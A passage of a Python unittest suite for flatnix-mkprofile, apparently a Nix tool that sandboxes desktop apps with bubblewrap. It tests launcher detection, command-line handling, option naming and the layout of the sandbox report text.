        """The target ends in the store, but on the way there is a link that
        the host can change."""
        os.symlink(self.pkg, self.top + "/current")
        os.symlink(self.top + "/current", self.pkg + "/by-host")
        os.symlink("lib", self.pkg + "/inside")
        for name, leaves in (("by-host", True), ("inside", False)):
            p = f"{self.pkg}/to-{name}"
            os.symlink(name + "/file", p)
            with self.subTest(name=name):
                real = self.pkg + ("/file" if leaves else "/lib/file")
                self.assertEqual(S._link_end(p, {}), (real, leaves))

    def test_is_executable_file(self):
        p = self.pkg + "/x"
        with open(p, "w"):
            pass
        for mode, want in ((0o644, False), (0o444, False), (0o755, True), (0o100, True)):
            os.chmod(p, mode)
            with self.subTest(mode=oct(mode)):
                self.assertIs(S.is_executable_file(p), want)
        for other in (self.pkg, p + "/none", "a\0b"):
            self.assertFalse(S.is_executable_file(other))


class ComponentHint(unittest.TestCase):
    """How to exempt a desktop component."""

    setUp, tearDown = ForeignWrappers.setUp, ForeignWrappers.tearDown
    root, put = ForeignWrappers.root, staticmethod(ForeignWrappers.put)
    OWN, app, spec = ForeignWrappers.OWN, ForeignWrappers.app, ForeignWrappers.spec

    def test_exclude_takes_the_pname(self):
        """`exclude` compares lib.getName, which is the pname. The name can
        have more in front of the version (bar-unstable-2026-01-01)."""
        from flatnix_mkprofile.cli import classify_spec

        for h, pname, want in (("a", "bar", "bar"), ("b", None, "bar-unstable")):
            r = self.app(h, "bar-unstable-2026-01-01", "bar", "bar")
            unit = "[Unit]\nPartOf=graphical-session.target\n[Service]\nExecStart=bar\n"
            self.put(r, "lib/systemd/user/bar.service", unit)
            spec = self.spec(r)
            if pname:
                spec["package"]["pname"] = pname
            with self.subTest(pname=pname), contextlib.redirect_stderr(io.StringIO()) as err:
                (found,) = classify_spec(spec)["desktopComponents"]["detected"]
                self.assertEqual((found["pname"], found["sandboxed"]), (want, True))
                self.assertIn(f'exclude = [ "{want}" ] runs it', err.getvalue())


class OtherBubblewrap(unittest.TestCase):
    """bwrap_launcher (security-tradeoffs.md 7.3): a program that starts
    another tool's bubblewrap sandbox, from its own text only."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.store = os.path.realpath(self._tmp.name)
        self._old_store = W.STORE
        set_store(self.store)
        self.bwrap = self.put("1111-bubblewrap-0.11/bin/bwrap", "\x7fELF\0bwrap", 0o755)

    def tearDown(self):
        set_store(self._old_store)
        self._tmp.cleanup()

    def put(self, rel, text, mode=0o644):
        p = os.path.join(self.store, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w") as f:
            f.write(text)
        os.chmod(p, mode)
        return p

    def test_script_runs_bwrap(self):
        s = self.put(
            "2222-wrapped/bin/app", f"#!/bin/sh\nexec {self.bwrap} --ro-bind / / app\n", 0o755
        )
        self.assertEqual(
            W.bwrap_launcher(s), "wrapped/bin/app is a script that runs bubblewrap-0.11/bin/bwrap"
        )

    def test_bwrap_itself(self):
        self.assertEqual(W.bwrap_launcher(self.bwrap), "runs bubblewrap-0.11/bin/bwrap")

    def test_launcher_with_config(self):
        # nixpak's shape: #!<launcher> <config.json> <app>
        launcher = self.put("3333-launcher/bin/launcher", "\x7fELF\0", 0o755)
        cfg = self.put("4444-config.json", json.dumps({"bwrap": {"exe": self.bwrap}}))
        s = self.put("5555-app/bin/app", f"#!{launcher}\n{cfg}\n/run/app\n", 0o755)
        self.assertEqual(
            W.bwrap_launcher(s),
            "app/bin/app is a script that names config.json, which names bubblewrap-0.11/bin/bwrap",
        )

    def test_not_a_launcher(self):
        # a compiled program that embeds bwrap's path (glycin's helper
        # sandboxes): never read
        elf = self.put("6666-viewer/bin/viewer", f"\x7fELF\0{self.bwrap}\0", 0o755)
        self.assertIsNone(W.bwrap_launcher(elf))
        # a script without bwrap, one naming a bwrap that does not exist,
        # and bwrap's package without bin/bwrap
        plain = self.put("7777-plain/bin/plain", f"#!/bin/sh\nexec {elf}\n", 0o755)
        self.assertIsNone(W.bwrap_launcher(plain))
        gone = self.put(
            "8888-gone/bin/gone", f"#!/bin/sh\nexec {self.store}/9999-x/bin/bwrap\n", 0o755
        )
        self.assertIsNone(W.bwrap_launcher(gone))
        named = self.put(
            "aaaa-named/bin/named", f"#!/bin/sh\n# {self.store}/1111-bubblewrap-0.11\n", 0o755
        )
        self.assertIsNone(W.bwrap_launcher(named))
        # bin/bwrapper is not bin/bwrap, also next to it
        self.put("1111-bubblewrap-0.11/bin/bwrapper", "x", 0o755)
        other = self.put("cccc-o/bin/o", f"#!/bin/sh\nexec {self.bwrap}per\n", 0o755)
        self.assertIsNone(W.bwrap_launcher(other))
        # a script too large to be a launcher
        big = self.put(
            "dddd-big/bin/big", "#!/bin/sh\n" + "#" * scripts.BWRAP_SCRIPT_MAX + self.bwrap, 0o755
        )
        self.assertIsNone(W.bwrap_launcher(big))

    def _policy(self, entries, other, policy="strict", matched=True):
        from types import SimpleNamespace

        class P(W.Plan):
            def __init__(self):
                self.policy = policy

            def override_entries(self, g):
                return entries

            def other_bubblewrap(self, g):
                return other

            def inner_sandbox_policy(self, g):
                return None

            def is_gecko(self, g):
                return False

        g = SimpleNamespace(
            app_id="io.example.Other",
            passthrough=None,
            res={"matched": matched, "method": "flathub" if matched else "strict"},
            inner=None,
            evidence=[],
        )
        P().check_group_policy(g)
        return g

    def test_warning_only_when_wrapped(self):
        # The build warning says the app is sandboxed by flatnix: not for a
        # group a later rule passes through (defaultPolicy = "unsandboxed")
        why = ["io.example.Other.desktop: app/bin/app is a script that runs bwrap"]
        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            g = self._policy([], why, policy="unsandboxed", matched=False)
        self.assertEqual(g.passthrough, "unmatched")
        self.assertNotIn("another tool's bubblewrap", err.getvalue())
        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            g = self._policy([], why)
        self.assertIsNone(g.passthrough)
        self.assertIn("another tool's bubblewrap", err.getvalue())
        self.assertNotIn("allowUserNamespaces", err.getvalue())

    def test_detection_never_unsandboxes(self):
        # The signal comes from the package's own files: on its own it must
        # not take the app out of flatnix's sandbox. The group stays
        # wrapped, with the evidence for the report's CHECK.
        why = ["io.example.Other.desktop: app/bin/app is a script that runs bwrap"]
        g = self._policy([], why)
        self.assertIsNone(g.passthrough)
        self.assertEqual(g.other_bwrap, why)
        # only the configuration passes it through (apps.<name>.enable = false)
        g = self._policy([("other", {"enable": False})], why)
        self.assertEqual(g.passthrough, "disabled")

    def test_report_check(self):
        from flatnix_mkprofile.cli import GROUP_KEYS, _row_lines

        self.assertIn("otherBubblewrap", GROUP_KEYS)
        g = {
            "appId": "io.example.Other",
            "method": "flathub",
            "source": "flathub",
            "pname": "other",
            "otherBubblewrap": [
                "io.example.Other.desktop: app/bin/app is a script that runs bwrap"
            ],
        }
        row = {
            "package": "other-1",
            "pname": "other",
            "decision": "wrapped",
            "reason": None,
            "groups": [g],
        }
        text = "\n".join(_row_lines(row))
        self.assertIn(
            "CHECK: starts another tool's bubblewrap sandbox (io.example.Other.desktop:"
            " app/bin/app is a script that runs bwrap). Sandboxed by flatnix, where that"
            " bubblewrap cannot start:",
            text,
        )
        self.assertIn("apps.other.enable = false", text)
        # allowUserNamespaces keeps the mount calls bubblewrap needs blocked
        # (the nsnomount seccomp variant): not a way to run it
        self.assertNotIn("allowUserNamespaces", text)
        self.assertNotIn("the other tool's policy applies", text)
        # a package name that is not a bare Nix identifier is quoted
        row["pname"] = g["pname"] = "other+1.0"
        text = "\n".join(_row_lines(row))
        self.assertIn('apps."other+1.0".enable = false', text)
        # a package without a pname: its app's name
        del row["pname"]
        self.assertEqual("\n".join(_row_lines(row)), text)


def report_entries(text):
    """report.txt with each logical line on one line: a line indented by 2,
    6 or 8+ columns (a wrapped continuation, or a group's CHECK/NOTE line)
    joins the line above it with one space (tests/vm/helpers.py
    report_entries does the same)."""
    out = []
    for ln in text.splitlines():
        ind = len(ln) - len(ln.lstrip(" "))
        if out and ln.strip() and (ind in (2, 6) or ind >= 8):
            out[-1] += " " + ln.strip()
        else:
            out.append(ln)
    return out


class CliCommandLine(unittest.TestCase):
    """flatnix-mkprofile's own command line: --help and --version on stdout
    with exit 0, usage errors with exit 125 (as flatnix-run)."""

    def run_main(self, *argv, env=None):
        from unittest import mock

        from flatnix_mkprofile.cli import main

        out, err = io.StringIO(), io.StringIO()
        environ = {k: v for k, v in os.environ.items() if k != "NIX_ATTRS_JSON_FILE"}
        with (
            mock.patch.dict(os.environ, env or environ, clear=True),
            contextlib.redirect_stdout(out),
            contextlib.redirect_stderr(err),
        ):
            rc = main(list(argv))
        return rc, out.getvalue(), err.getvalue()

    def test_help(self):
        from flatnix_mkprofile.cli import COMMANDS

        for flag in ("-h", "--help"):
            rc, out, err = self.run_main(flag)
            self.assertEqual((rc, err), (0, ""))
            lines = out.splitlines()
            for c in COMMANDS:
                # one line per subcommand
                self.assertEqual(
                    len([ln for ln in lines if ln.startswith(f"  flatnix-mkprofile {c} ")]), 1, c
                )
        # `<subcommand> --help` before $NIX_ATTRS_JSON_FILE is read
        for c in COMMANDS:
            rc, out, err = self.run_main(c, "--help")
            self.assertEqual((rc, err), (0, ""), c)
            self.assertTrue(out.startswith(f"usage: flatnix-mkprofile {c} "), out)
            self.assertEqual(len(out.splitlines()), 1, out)

    def test_version(self):
        from flatnix_mkprofile import VERSION

        self.assertEqual(self.run_main("--version"), (0, f"flatnix-mkprofile {VERSION}\n", ""))

    def test_usage_errors(self):
        rc, out, err = self.run_main()
        self.assertEqual((rc, out), (125, ""))
        self.assertIn("flatnix-mkprofile report ", err)
        rc, out, err = self.run_main("nosuch")
        self.assertEqual((rc, out), (125, ""))
        self.assertIn("unknown subcommand 'nosuch'", err)
        # builders take no arguments: refused before $NIX_ATTRS_JSON_FILE
        for c in ("wrap", "wrap-cli", "report"):
            rc, out, err = self.run_main(c, "extra")
            self.assertEqual((rc, out), (125, ""), c)
            self.assertIn(f"flatnix-mkprofile {c}: unexpected argument 'extra'", err)
        self.assertEqual(self.run_main("classify", "x")[0], 125)
        self.assertEqual(self.run_main("check-profile")[0], 125)
        self.assertEqual(self.run_main("check-profile", "--schema")[0], 125)
        with self.assertRaises(SystemExit) as cm, contextlib.redirect_stderr(io.StringIO()):
            self.run_main("fhs-launchers", "--rootfs", "/x")
        self.assertEqual(cm.exception.code, 125)
        # a builder without its attributes still says why
        with self.assertRaises(SystemExit) as cm:
            self.run_main("report")
        self.assertIn("NIX_ATTRS_JSON_FILE is not set", str(cm.exception.code))


class OptionNames(unittest.TestCase):
    """Build errors and the report name a per-app setting after where it
    came from (spec.origin, set by modules/wrap.nix and lib/wrapPackage.nix)."""

    def plan(self, origin, overrides):
        p, g = DisplayPolicyLayer.plan(self, overrides=overrides)
        if origin is not None:
            p.spec["origin"] = origin
        return p, g

    def error(self, origin, overrides):
        p, g = self.plan(origin, overrides)
        with self.assertRaises(W.BuildError) as cm:
            p.build_permissions(g)
        return str(cm.exception)

    def test_option_name(self):
        p, _g = self.plan(None, {})
        self.assertEqual(p.option_name("fake", "permissions"), "apps.fake.permissions")
        self.assertEqual(p.option_name("fake"), "apps.fake")
        p, _g = self.plan({"apps": "security.flatnix.apps"}, {})
        self.assertEqual(p.option_name("fake", "x11"), "security.flatnix.apps.fake.x11")
        direct = {"key": "fake", "via": "flatnix.lib.wrapPackage", "alsoOverride": False}
        p, _g = self.plan({"apps": "overrides", "direct": direct}, {})
        self.assertEqual(
            p.option_name("fake", "permissions"), "flatnix.lib.wrapPackage argument permissions"
        )
        self.assertEqual(p.option_name("fake"), "flatnix.lib.wrapPackage arguments")
        # another key: the function's `overrides`
        self.assertEqual(
            p.option_name("org.example.Fake", "spawn"), 'overrides."org.example.Fake".spawn'
        )
        # a key that is not a bare Nix identifier is quoted (and escaped),
        # so the name is an attribute path Nix reads back as written
        p, _g = self.plan({"apps": "security.flatnix.apps"}, {})
        self.assertEqual(
            p.option_name("org.example.Fake", "permissions"),
            'security.flatnix.apps."org.example.Fake".permissions',
        )
        self.assertEqual(p.option_name("in"), 'security.flatnix.apps."in"')
        self.assertEqual(p.option_name('a"b${c}\\d'), 'security.flatnix.apps."a\\"b\\${c}\\\\d"')
        p, _g = self.plan({"apps": "overrides", "direct": direct | {"alsoOverride": True}}, {})
        self.assertEqual(
            p.option_name("fake", "permissions"),
            "flatnix.lib.wrapPackage argument permissions or overrides.fake.permissions",
        )

    def test_build_errors(self):
        bad = {"fake": {"permissions": ["--share=nonsense"]}}
        self.assertTrue(
            self.error(None, bad).startswith("apps.fake.permissions (fake-1.0): invalid finish-arg")
        )
        self.assertTrue(
            self.error({"apps": "security.flatnix.apps"}, bad).startswith(
                "security.flatnix.apps.fake.permissions (fake-1.0): invalid finish-arg"
            )
        )
        lib = {"apps": "overrides", "direct": {"key": "fake", "via": "flatnix.lib.wrapPackage"}}
        self.assertTrue(
            self.error(lib, bad).startswith(
                "flatnix.lib.wrapPackage argument permissions (fake-1.0): invalid finish-arg"
            )
        )
        env = {"fake": {"envPassthrough": ["1BAD"]}}
        self.assertTrue(
            self.error(lib, env).startswith("flatnix.lib.wrapPackage argument envPassthrough:")
        )
        bind = {"fake": {"extraBinds": [{"src": "relative"}]}}
        self.assertTrue(
            self.error({"apps": "security.flatnix.apps"}, bind).startswith(
                "security.flatnix.apps.fake.extraBinds (fake-1.0):"
            )
        )

    def test_report_labels(self):
        # the grants the report marks name the option the same way
        p, g = self.plan(
            {"apps": "security.flatnix.apps"},
            {"fake": {"permissions": ["--filesystem=~/shared:create"]}},
        )
        p.build_permissions(g)
        self.assertEqual(
            g.user_home_grants,
            [{"grant": "~/shared:create", "option": "security.flatnix.apps.fake.permissions"}],
        )


class ReportText(unittest.TestCase):
    """report.txt (cli.report_text): summary first, packages that need a
    look first, packages without a GUI entry as a count, wrapped lines,
    one section header style."""

    @staticmethod
    def group(app_id, **kw):
        return {
            "appId": app_id,
            "method": "metainfo",
            "source": "flathub",
            "layers": ["flathub:" + app_id],
            "hostTheming": True,
        } | kw

    def rows(self):
        def row(name, decision, reason=None, groups=(), **kw):
            return {
                "package": name,
                "pname": name.rsplit("-", 1)[0],
                "decision": decision,
                "reason": reason,
                "groups": list(groups),
            } | kw

        strict = self.group(
            "org.flatnix.unknown", method="synthesized", source="strict", layers=["strict"]
        )
        return [
            row("good-1.0", "wrapped", groups=[self.group("org.example.Good")]),
            row("tool-1.0", "passthrough", "no-gui-entry"),
            row("unknown-1.0", "wrapped", groups=[strict]),
            row("vim-9.0", "not-wrapped", "builtin-exclude"),
            row("shadow-4.0", "passthrough", "no-gui-entry"),
            row("shadow-4.0", "passthrough", "no-gui-entry"),
            row("broken-1.0", "error", "cannot tell which program these launchers start"),
            row(
                "systemd-1",
                "passthrough",
                "system-component:share/polkit-1/actions",
                unsandboxedGui=[],
            ),
            row(
                "wide-1.0",
                "wrapped",
                groups=[self.group("org.example.Wide", broadGrants=["host"], hostTheming=False)],
            ),
            row("good-1.0", "wrapped", groups=[self.group("org.example.Good")]),
        ]

    def test_layout(self):
        from flatnix_mkprofile.cli import REPORT_LEGEND, REPORT_WIDTH, report_text

        text = report_text(self.rows(), spawn={"available": True, "status": "on"})
        lines = text.splitlines()
        # the summary, the apps likely not to start, the Spawn line and a
        # blank line
        self.assertEqual(
            lines[:4],
            [
                "Summary: sandboxed 3 (2 need a look), not sandboxed 2, skipped 2"
                " (no GUI entry), errors 1",
                "Likely not to start: none",
                "Spawn (apps starting sandboxed helper processes): on",
                "",
            ],
        )
        self.assertEqual(text.count("\nLegend:\n"), 1)
        for x in REPORT_LEGEND:
            self.assertLessEqual(len(x), REPORT_WIDTH, x)
        heads = [ln for ln in lines if ln.startswith("===")]
        self.assertEqual(
            heads,
            [
                "=== Need a look ===",
                "=== Sandboxed ===",
                "=== Not sandboxed ===",
                "=== Host theming ===",
            ],
        )
        for ln in lines:
            self.assertLessEqual(len(ln), REPORT_WIDTH, ln)
        sec = {}
        cur = None
        for ln in report_entries(text):
            if ln.startswith("=== "):
                cur = ln
                sec[cur] = []
            elif cur and ln and not ln.startswith("("):
                sec[cur].append(ln)
        # CHECK packages and errors first, in their order; a package with
        # only NOTE lines needs no decision
        look = [ln.split()[0] for ln in sec["=== Need a look ==="] if not ln.startswith(" ")]
        # a host grant: not meaningfully sandboxed, so a CHECK that needs a look
        self.assertEqual(look, ["unknown-1.0", "broken-1.0", "wide-1.0"])
        self.assertIn(
            "    org.flatnix.unknown                      method=synthesized source=strict"
            " CHECK: unknown app sandboxed with the strict profile (no network, no bus names,"
            " no host files): grant permissions with apps.unknown.permissions or exclude it",
            sec["=== Need a look ==="],
        )
        wide = "    org.example.Wide                         method=metainfo    source=flathub"
        self.assertIn(
            wide + " CHECK: not meaningfully sandboxed: host reaches the raw session bus",
            "\n".join(sec["=== Need a look ==="]),
        )
        # a package listed twice is shown once
        self.assertEqual(
            sec["=== Sandboxed ==="][:2],
            [
                "good-1.0                                 wrapped",
                "    org.example.Good                         method=metainfo    source=flathub",
            ],
        )
        # wide-1.0 is not meaningfully sandboxed: under "Need a look" only
        self.assertEqual(len(sec["=== Sandboxed ==="]), 2)
        self.assertEqual(
            sec["=== Not sandboxed ==="],
            [
                "vim-9.0                                  not-wrapped  builtin-exclude",
                "systemd-1                                passthrough"
                "  system-component:share/polkit-1/actions",
                "2 packages without a GUI entry (passthrough no-gui-entry): not listed here,"
                " report.json lists them",
            ],
        )
        self.assertNotIn("tool-1.0", text)
        self.assertEqual(
            sec["=== Host theming ==="],
            ["    on: org.example.Good org.flatnix.unknown", "    off:org.example.Wide"],
        )

    def test_only_listed_apps(self):
        from flatnix_mkprofile.cli import report_text

        line = (
            "Only listed apps are sandboxed (onlyListedApps): 412 other packages are left as they"
            " are, unsandboxed, and"
        )
        rows = [r for r in self.rows() if r["reason"] != "no-gui-entry"]
        off = report_entries(report_text(rows))
        on = report_entries(report_text(rows, only_listed={"leftAlone": 412}))
        # one line below the summary, and only the way out changes
        self.assertTrue(on[1].startswith(line), on[1])
        self.assertIn("apps.<package name>.enable = true", on[1])
        on = [line.replace("take it off the list", "exclude it") for line in on]
        self.assertEqual(on[:1] + on[2:], off)

    def test_only_listed_apps_without_gui_entry(self):
        from flatnix_mkprofile.cli import report_text

        # the user named them, so they are not only a number
        text = report_text(self.rows(), only_listed={"leftAlone": 412})
        look = text.partition("=== Need a look ===")[2].partition("\n===")[0]
        for name in ("tool-1.0", "shadow-4.0"):
            self.assertRegex(
                look, rf"(?m)^{name} +passthrough +no-gui-entry\n +\(CHECK: .*UNSANDBOXED"
            )
        self.assertIn("skipped 0 (no GUI entry)", text.splitlines()[0])

    def test_only_listed_apps_that_stay_as_they_are(self):
        """The way out is the list: evaluation warns about a listed app that
        `exclude` names."""
        from flatnix_mkprofile.cli import REPORT_LEGEND, report_text

        def row(name, decision="wrapped", **kw):
            return {"package": f"{name}-1.0", "pname": name, "decision": decision} | {
                "reason": None,
                "groups": [],
                **kw,
            }

        bar = {"owner": "bar-1.0", "pname": "bar", "evidence": ["layer-shell"]}
        refused = [{"id": "org.gtk.Demo", "reason": "reserved"}]
        member = {"package": "x-daemon-1.0", "reason": "system-component:x", "files": []}
        rows = [
            row("optout", "not-wrapped", selfOptOut=True),
            row("foreign", "not-wrapped", foreignWrappers=["foreign-1.0"]),
            row("bundle", unwrappedMembers=[member]),
            row("bar", desktopComponents=[bar | {"sandboxed": True}]),
            row("demo", groups=[self.group("org.example.Demo", refusedOwnIds=refused)]),
            row(
                "strict",
                groups=[self.group("org.flatnix.s", method="synthesized", source="strict")],
            ),
        ]
        for listed, there, n, gone in (
            (None, "exclude", 8, "off the list"),
            ({"leftAlone": 1}, "off the list", 7, "exclude"),
        ):
            text = report_text(rows, only_listed=listed, sandboxed_components=[bar])
            text = " ".join(text.replace("\n".join(REPORT_LEGEND), "").split())
            self.assertEqual((text.count(there), text.count(gone)), (n, 0), text)

    def test_only_listed_apps_json(self):
        from flatnix_mkprofile.cli import cmd_report

        for value in ({"leftAlone": 3}, None):
            with tempfile.TemporaryDirectory() as d:
                out, attrs = os.path.join(d, "out"), os.path.join(d, "attrs.json")
                flatnix = {"report": [], "spawn": None, "database": None, "sections": []}
                if value:
                    flatnix["onlyListedApps"] = value
                with open(attrs, "w", encoding="utf-8") as f:
                    json.dump({"flatnix": flatnix, "outputs": {"out": out}}, f)
                with mock.patch.dict(os.environ, {"NIX_ATTRS_JSON_FILE": attrs}):
                    cmd_report([])
                with open(os.path.join(out, "report.json"), encoding="utf-8") as f:
                    self.assertEqual(json.load(f)["onlyListedApps"], value)
                with open(os.path.join(out, "report.txt"), encoding="utf-8") as f:
                    self.assertEqual("(onlyListedApps): 3 other" in f.read(), bool(value))

    def test_wrap_line(self):
        from flatnix_mkprofile.cli import wrap_line

        self.assertEqual(wrap_line("    short"), ["    short"])
        long = "        CHECK: " + " ".join(["word"] * 40)
        got = wrap_line(long)
        self.assertGreater(len(got), 1)
        self.assertTrue(all(len(x) <= 100 for x in got), got)
        self.assertTrue(all(x.startswith("          word") for x in got[1:]), got)
        self.assertEqual(report_entries("\n".join(["    g", *got])), ["    g " + long.strip()])
        # a word longer than the width is not split
        self.assertEqual(wrap_line("    " + "x" * 120), ["    " + "x" * 120])

    def test_included_reports(self):
        from flatnix_mkprofile.cli import report_text

        hm = report_text(self.rows()[:2])
        text = report_text(self.rows()[:1], included=[("Home Manager user alice", hm)])
        self.assertEqual(text.count("Legend:"), 1)
        tail = text.split("\n=== Home Manager user alice ===\n", 1)[1]
        self.assertTrue(tail.startswith("Summary: sandboxed 1, not sandboxed 0, skipped 1"), tail)
        self.assertIn("=== Sandboxed ===", tail)

    def test_desktop_component_needs_a_look(self):
        from flatnix_mkprofile.cli import report_text

        evidence = ["share/dbus-1/services/org.example.Shell.service"]
        row = {
            "package": "shell-1.0",
            "pname": "shell",
            "decision": "passthrough",
            "reason": "desktop-component",
            "groups": [],
            "unsandboxedGui": [],
            "desktopComponents": [{"owner": "shell-1.0", "evidence": evidence}],
        }
        comp = [{"package": "shell-1.0", "owner": "shell-1.0", "evidence": evidence}]
        text = report_text([row], components=comp)
        self.assertTrue(
            text.startswith(
                "Summary: sandboxed 0, not sandboxed 1 (1 need a look), skipped 0 (no GUI entry)\n"
            ),
            text,
        )
        look = text.split("=== Need a look ===", 1)[1].split("\n=== ", 1)[0]
        self.assertIn("shell-1.0", look)
        self.assertNotIn("=== Not sandboxed ===", text)

    def test_empty(self):
        from flatnix_mkprofile.cli import report_text

        text = report_text([])
        self.assertTrue(
            text.startswith("Summary: sandboxed 0, not sandboxed 0, skipped 0 (no GUI entry)\n")
        )
        self.assertNotIn("===", text)

    def test_error_and_system_component_checks(self):
        from flatnix_mkprofile.cli import report_text

        rows = self.rows()
        rows[7]["unsandboxedGui"] = ["org.example.Settings.desktop"]
        text = report_text(rows)
        self.assertIn("not sandboxed 2 (1 need a look)", text.splitlines()[0])
        look = text.split("=== Need a look ===", 1)[1].split("=== Sandboxed ===", 1)[0]
        self.assertIn("systemd-1", look)
        self.assertIn("broken-1.0                               error        cannot tell", look)


class ReportFirstHour(unittest.TestCase):
    """report.txt for a first read: the summary and the apps that are
    likely not to start come first, the Spawn line says what Spawn is,
    every CHECK and NOTE names the concrete apps.<key> of its app, and
    CHECK is kept for what may break an app or is weaker than Flatpak:
    what is the same as under Flatpak, or only possible, is a NOTE."""

    @staticmethod
    def row(pname="foo", **g):
        group = {
            "appId": "org.example.Foo",
            "method": "alias",
            "source": "flathub",
            "pname": pname,
            "layers": ["flathub:org.example.Foo"],
        } | g
        return {
            "package": f"{pname}-1.0",
            "pname": pname,
            "decision": "wrapped",
            "reason": None,
            "groups": [group],
        }

    def lines(self, row, spawn=None, shim=None):
        from flatnix_mkprofile.cli import _row_lines

        return report_entries("\n".join(_row_lines(row, spawn, shim)))

    def marks(self, row, spawn=None, shim=None):
        """The CHECK and NOTE lines of a row, each from its mark on."""
        import re

        out = []
        for ln in "\n".join(self.lines(row, spawn, shim)).split("\n"):
            out += re.findall(r"\(?((?:CHECK|NOTE): .*?)(?= (?:CHECK|NOTE): |$)", ln)
        return out

    def test_header_order(self):
        from flatnix_mkprofile.cli import report_text

        text = report_text(
            [self.row(x11={"mode": "deny", "action": "no-display"})],
            spawn={"available": True, "status": "on (flatnix-flatpak-portal.service)"},
            host={"landlockOldKernel": "6.6.1"},
        )
        lines = text.splitlines()
        self.assertTrue(lines[0].startswith("Summary: sandboxed 1 (1 need a look),"), lines[0])
        self.assertEqual(lines[1], "Likely not to start: foo")
        self.assertEqual(
            lines[2],
            "Spawn (apps starting sandboxed helper processes): on (flatnix-flatpak-portal.service)",
        )
        self.assertTrue(lines[3].startswith("CHECK: configured kernel 6.6.1"), lines[3])
        self.assertIn("\n\nLegend:\n", text)
        # an empty report: the summary and "none"
        self.assertEqual(
            report_text([]).splitlines()[:2],
            [
                "Summary: sandboxed 0, not sandboxed 0, skipped 0 (no GUI entry)",
                "Likely not to start: none",
            ],
        )

    def test_spawn_header_plain_words(self):
        from flatnix_mkprofile.cli import spawn_header

        label = "Spawn (apps starting sandboxed helper processes)"
        self.assertEqual(spawn_header({"available": False}), label + ": off")
        self.assertEqual(
            spawn_header({"available": True, "defaultAccess": "all"}),
            label + ": on, default access all (every app without apps.<name>.spawn)",
        )

    def test_likely_not_to_start(self):
        from flatnix_mkprofile.cli import likely_not_to_start, report_text

        starts = [
            ("x11", {"mode": "deny", "action": "no-display"}),
            ("x11", {"mode": "fallback-x11", "action": "no-display"}),
            (
                "x11",
                {
                    "mode": "wayland-preferred",
                    "action": "fallback",
                    "detection": {"found": False, "complete": True},
                },
            ),
            ("refusedOwnIds", [{"id": "org.gtk.Demo", "reason": "reserved"}]),
            ("declaredIdsNotOwned", ["io.example.Up"]),
            ("compatPrograms", {"programs": ["lib/x/helper32"]}),
            ("otherBubblewrap", ["a.desktop: bin/a runs bwrap"]),
        ]
        for k, v in starts:
            r = self.row(**{k: v})
            self.assertEqual(likely_not_to_start([r]), ["foo"], k)
        # row-level: a desktop component sandboxed, Chromium's sandbox
        r = self.row()
        r["desktopComponents"] = [{"owner": "foo-1.0", "evidence": ["x"], "sandboxed": True}]
        self.assertEqual(likely_not_to_start([r]), ["foo"])
        r = self.row()
        r["chromiumSandbox"] = ["bin/foo"]
        self.assertEqual(likely_not_to_start([r]), ["foo"])
        # a feature that may break, or weaker than Flatpak: not listed
        for k, v in (
            ("escapeGrantsDropped", ["~/.gnupg"]),
            ("innerSandboxDisabled", ["--no-sandbox"]),
            ("userNamespaces", True),
            ("hostGrants", ["host"]),
            ("method", "synthesized"),
        ):
            r = self.row(**{k: v})
            if k == "method":
                r["groups"][0] |= {"source": "strict", "layers": ["strict"]}
            self.assertEqual(likely_not_to_start([r]), [], k)
        # an app ID key when the package name has a dot, each key once,
        # passthrough groups never
        r = self.row(pname="a.b", x11={"mode": "deny", "action": "no-display"})
        self.assertEqual(likely_not_to_start([r, r]), ['"org.example.Foo"'])
        r = self.row(passthrough="excluded", x11={"mode": "deny", "action": "no-display"})
        self.assertEqual(likely_not_to_start([r]), [])
        text = report_text([self.row(x11={"mode": "deny", "action": "no-display"})])
        self.assertEqual(text.splitlines()[1], "Likely not to start: foo")

    def test_concrete_apps_key(self):
        # every CHECK and NOTE names the apps.<key> of its app, never the
        # placeholder apps.<name>
        on = {"available": True, "status": "on"}
        g = {
            "x11": {
                "mode": "wayland-preferred",
                "action": "fallback",
                "userGranted": True,
                "detection": {"found": False},
            },
            "multiarch": {"from": ["nix-fhs:multiarch"]},
            "compatPrograms": {"programs": ["lib/x/h32"], "cut": True},
            "refusedOwnIds": [{"id": "org.gtk.Demo", "reason": "reserved"}],
            "declaredIdsNotOwned": ["io.example.Up"],
            "trayNameNotGranted": "org.kde.StatusNotifierItem-2-1",
            "escapeGrantsDropped": ["~/.gnupg"],
            "escapeTrayNamesKept": ["org.kde.StatusNotifierItem-2-1"],
            "escapeGrantsKept": ["~/.kube"],
            "hostGrants": ["host"],
            "broadGrants": ["home", "xdg-download:ro"],
            "narrowing": {"kept": [{"grant": "home", "reason": "acknowledged"}]},
            "gecko": True,
            "userNamespaces": True,
            "userNamespacesWithheld": ["xdg-run/pipewire-0"],
            "ioUring": "deny",
            "ephemeral": True,
            "limits": {"tasksMax": 10},
            "spawn": "all",
            "spawnPerApp": True,
            "dynamicLauncher": True,
        }
        for pname, key in (("foo", "foo"), ("with", '"with"'), ("a.b", '"org.example.Foo"')):
            text = "\n".join(self.lines(self.row(pname=pname, **g), on))
            self.assertNotIn("apps.<name>", text, pname)
            self.assertIn(f"apps.{key}.permissions", text, pname)
            self.assertIn(f"apps.{key}.x11", text, pname)
            self.assertIn(f"apps.{key}.appId", text, pname)

    def test_reclassified(self):
        on = {"available": True, "status": "on"}

        def mark(row, needle, spawn=on, shim=None):
            hits = [x for x in self.marks(row, spawn, shim) if needle in x]
            self.assertEqual(len(hits), 1, (needle, self.marks(row, spawn, shim)))
            return hits[0].split(":", 1)[0]

        # the same as under Flatpak, or only possible: NOTE
        for g, needle in (
            ({"x11": {"mode": "wayland-preferred", "action": "kept-x11-only"}}, "X11 app"),
            (
                {
                    "x11": {
                        "mode": "wayland-preferred",
                        "action": "kept-x11-client",
                        "detection": {"x11": {"program": "bin/foo", "symbol": "XOpenDisplay"}},
                    }
                },
                "X11 kept",
            ),
            ({"x11": {"mode": "wayland-preferred", "action": "kept-fhs-declared"}}, "X11 kept"),
            (
                {
                    "x11": {
                        "mode": "wayland-preferred",
                        "action": "fallback",
                        "detection": {"found": True, "evidence": "bin/foo -> lib/libwayland.so"},
                    }
                },
                "x11 -> fallback-x11",
            ),
            ({"x11": {"withNetwork": True}}, "X11 + network"),
